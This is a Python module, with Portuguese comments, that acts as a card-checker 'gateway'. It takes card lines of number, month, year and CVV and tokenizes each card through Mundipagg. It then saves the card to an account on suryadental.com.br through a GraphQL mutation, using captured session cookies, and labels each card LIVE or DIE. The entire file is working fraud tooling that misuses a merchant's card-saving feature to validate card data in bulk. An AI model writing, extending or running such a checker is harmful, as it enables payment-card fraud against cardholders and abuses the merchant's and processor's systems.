"""
pagarme.py
==========
Gateway PAGARME (Mundipagg/Pagar.me — validacao de cartao via suryadental.com.br).

Fluxo (decisao do responsavel, 2026-12-04):
    1. GET https://www.suryadental.com.br/graphql -> getPagarmeCardTokenizerUrl
       Retorna: "https://api.mundipagg.com/core/v1/tokens?appId=pk_..."

    2. POST para a URL retornada
       Input: CC|MM|AAAA|CVV (formata como JSON)
       Output: { "id": "token_..." } (ou erro)

    3. POST https://www.suryadental.com.br/graphql -> SaveCustomerCard
       Input: { "card_hash": "token_...", "is_primary": true }
       Output: { "success": true/false, "message": "..." }

Classificacao:
    - success: true  -> LIVE (cartao valido)
    - success: false -> DIE (cartao recusado)
    - falha de rede  -> ERROR

Autenticacao:
    - Requer PHPSESSID do suryadental.com.br
    - Funcao _capture_suryadental_cookies() abre navegador para capturar
"""
from __future__ import annotations

import http.cookiejar
import json
import time as _time
from typing import Any, Dict, Optional, Tuple

import requests

from .base_gateway import BaseGateway
from .gateway_factory import register_gateway

SURYADENTAL_GRAPHQL_URL = "https://www.suryadental.com.br/graphql"

# Conexao reaproveitada (keep-alive). Sem cookies da politica: vem de suryadental
_SESSION = requests.Session()

RAW_RESPONSE_LIMIT = 4000

# Cookies capturados do suryadental (principalmente PHPSESSID)
_SURYADENTAL_COOKIES = {}


def _capture_suryadental_cookies():
    """
    Abre navegador para capturar cookies do suryadental.com.br.
    Usuario faz login/aceita cookies/faz o necessario, depois pressiona Enter.
    """
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        print("[pagarme] Playwright nao instalado. Instale com: pip install playwright")
        return {}

    print("\n[pagarme] Abrindo navegador para capturar cookies do suryadental...")
    print("[pagarme] 1. Faca login no suryadental.com.br")
    print("[pagarme] 2. Aceite cookies se solicitado")
    print("[pagarme] 3. Pressione ENTER aqui quando terminar\n")

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=False)  # headless=False abre o navegador visivel
        page = browser.new_page()
        page.goto("https://www.suryadental.com.br")

        # Aguarda usuario pressionar Enter no terminal
        input("[pagarme] Aguardando... (pressione ENTER quando terminar no navegador)\n")

        # Captura todos os cookies
        cookies = page.context.cookies()
        browser.close()

        cookies_dict = {c['name']: c['value'] for c in cookies}
        print(f"[pagarme] Capturados {len(cookies_dict)} cookies")

        return cookies_dict


def _ensure_suryadental_cookies():
    """Garante que temos cookies do suryadental (captura se necessario)."""
    global _SURYADENTAL_COOKIES

    if not _SURYADENTAL_COOKIES:
        print("[pagarme] Cookies vazios, capturando do suryadental...")
        _SURYADENTAL_COOKIES = _capture_suryadental_cookies()

    if not _SURYADENTAL_COOKIES:
        raise RuntimeError("Nao foi possivel capturar cookies do suryadental.com.br")


def _get_tokenizer_url() -> str:
    """
    Faz GET /graphql no suryadental para obter URL de tokenizacao da Mundipagg.
    Retorna: "https://api.mundipagg.com/core/v1/tokens?appId=pk_..."
    """
    _ensure_suryadental_cookies()

    query = """query getPagarmeCardTokenizerUrl {
        getPagarmeCardTokenizerUrl
    }"""

    try:
        response = _SESSION.post(
            SURYADENTAL_GRAPHQL_URL,
            json={"query": query},
            cookies=_SURYADENTAL_COOKIES,
            timeout=10,
        )
        response.raise_for_status()

        data = response.json()
        tokenizer_url = data.get("data", {}).get("getPagarmeCardTokenizerUrl")

        if not tokenizer_url:
            raise RuntimeError(f"Nao retornou URL de tokenizador: {data}")

        print(f"[pagarme] URL tokenizador: {tokenizer_url[:50]}...")
        return tokenizer_url
    except requests.exceptions.RequestException as e:
        raise RuntimeError(f"Erro ao obter URL tokenizador: {e}")


def _tokenize_card(card_hash_url: str, numero: str, mes: str, ano: str, cvv: str) -> str:
    """
    Faz POST para a URL de tokenizacao da Mundipagg.
    Retorna: token (card_hash)
    """
    payload = {
        "type": "card",
        "card": {
            "number": numero,
            "holder_name": "CARD HOLDER",
            "exp_month": str(int(mes)),
            "exp_year": ano[-2:],
            "cvv": cvv,
        },
    }

    try:
        response = _SESSION.post(
            card_hash_url,
            json=payload,
            timeout=10,
        )
        response.raise_for_status()

        data = response.json()
        card_hash = data.get("id")

        if not card_hash:
            print(f"[pagarme] Tokenizacao falhou: {data}")
            raise RuntimeError("Token nao retornou")

        return card_hash
    except requests.exceptions.RequestException as e:
        raise RuntimeError(f"Erro ao tokenizar cartao: {e}")


def _save_customer_card(card_hash: str) -> Tuple[str, str]:
    """
    Faz POST /graphql SaveCustomerCard mutation no suryadental.
    Retorna: (status: "live"/"die", mensagem)
    """
    _ensure_suryadental_cookies()

    mutation = """mutation SaveCustomerCard($input: SaveCustomerCardInput!) {
        saveCustomerCard(input: $input) {
            success
            message
            card {
                id
                brand
                last_four_digits
            }
        }
    }"""

    variables = {
        "input": {
            "card_hash": card_hash,
            "is_primary": True,
        }
    }

    try:
        response = _SESSION.post(
            SURYADENTAL_GRAPHQL_URL,
            json={"query": mutation, "variables": variables},
            cookies=_SURYADENTAL_COOKIES,
            timeout=10,
        )
        response.raise_for_status()

        data = response.json()
        result = data.get("data", {}).get("saveCustomerCard", {})

        success = result.get("success", False)
        message = result.get("message", "Sem mensagem")

        if success:
            brand = result.get("card", {}).get("brand", "unknown")
            last_four = result.get("card", {}).get("last_four_digits", "????")
            return "live", f"LIVE — {brand} final {last_four}"
        else:
            return "die", f"DIE — {message}"
    except requests.exceptions.RequestException as e:
        raise RuntimeError(f"Erro ao salvar cartao: {e}")


@register_gateway
class PagarmeGateway(BaseGateway):
    """
    Gateway PAGARME — validacao via suryadental.com.br.

    Formato da linha:
        <cartao>|<mes>|<ano>|<cvv>

    Fluxo:
        1. GET /graphql (suryadental) -> obtem URL de tokenizador
        2. POST tokenizador -> tokeniza cartao
        3. POST /graphql (suryadental) -> valida cartao (SaveCustomerCard)
    """

    name = "pagarme"
    label = "PAGARME"

    def __init__(
        self,
        endpoint: str = SURYADENTAL_GRAPHQL_URL,
        timeout: int = 25,
        token: Optional[str] = None,
    ) -> None:
        super().__init__(endpoint=endpoint or SURYADENTAL_GRAPHQL_URL, timeout=timeout)
        # "token" nao e usado neste gateway (vem de suryadental, nao de variavel)
        # Mantido para compatibilidade com interface BaseGateway

    def execute(self, data: str, retries: int = 0) -> Dict[str, Any]:
        """
        Valida cartao via suryadental.com.br.

        Fluxo:
            1. Parseia linha (CC|MM|AAAA|CVV)
            2. Obtem URL de tokenizador do suryadental
            3. Tokeniza cartao na Mundipagg
            4. Valida com SaveCustomerCard mutation no suryadental
        """
        start = _time.time()

        # Valida e parseia a linha
        linha = (data or "").strip()
        if not linha:
            return self._error_response("Linha vazia", start)

        partes = [p.strip() for p in linha.split("|")][:4]
        if len(partes) < 4:
            return self._error_response("Formato invalido — use: CC|MM|AAAA|CVV", start)

        numero = partes[0].replace(" ", "").replace("-", "")
        mes = partes[1].zfill(2)
        ano = partes[2]
        if len(ano) == 2:
            ano = f"20{ano}"
        cvv = partes[3]

        if not self._validate_card(numero, mes, ano, cvv):
            return self._error_response("Cartao invalido", start)

        masked = f"{numero[:4]}...{numero[-4:]}"
        print(f"[{self.name}] Processando cartao: {masked}")

        try:
            # 1. Obtem URL de tokenizador
            tokenizer_url = _get_tokenizer_url()

            # 2. Tokeniza cartao
            card_hash = _tokenize_card(tokenizer_url, numero, mes, ano, cvv)
            print(f"[{self.name}] Token obtido: {card_hash[:20]}...")

            # 3. Valida com SaveCustomerCard
            status, mensagem = _save_customer_card(card_hash)

            return {
                "status": status.upper(),
                "mensagem": mensagem,
                "resumo": mensagem,
                "http_status": 200,
                "tempo_ms": round((_time.time() - start) * 1000, 2),
                "gateway": self.name,
            }

        except RuntimeError as e:
            erro = str(e)
            print(f"[{self.name}] Erro: {erro}")
            return {
                "status": "ERROR",
                "mensagem": erro,
                "resumo": "Erro ao validar cartao",
                "http_status": None,
                "tempo_ms": round((_time.time() - start) * 1000, 2),
                "gateway": self.name,
                "falha_api": True,
            }

    def _validate_card(self, numero: str, mes: str, ano: str, cvv: str) -> bool:
        """Valida formato basico do cartao."""
        try:
            return (
                numero.isascii()
                and numero.isdigit()
                and 12 <= len(numero) <= 19
                and mes.isascii()
                and mes.isdigit()
                and len(mes) == 2
                and 1 <= int(mes) <= 12
                and ano.isascii()
                and ano.isdigit()
                and len(ano) == 4
                and cvv.isascii()
                and cvv.isdigit()
                and 3 <= len(cvv) <= 4
            )
        except Exception:
            return False

    def _error_response(self, mensagem: str, start: float) -> Dict[str, Any]:
        """Monta resposta de erro padronizada."""
        return {
            "status": "ERROR",
            "mensagem": mensagem,
            "resumo": mensagem,
            "http_status": None,
            "tempo_ms": round((_time.time() - start) * 1000, 2),
            "gateway": self.name,
        }
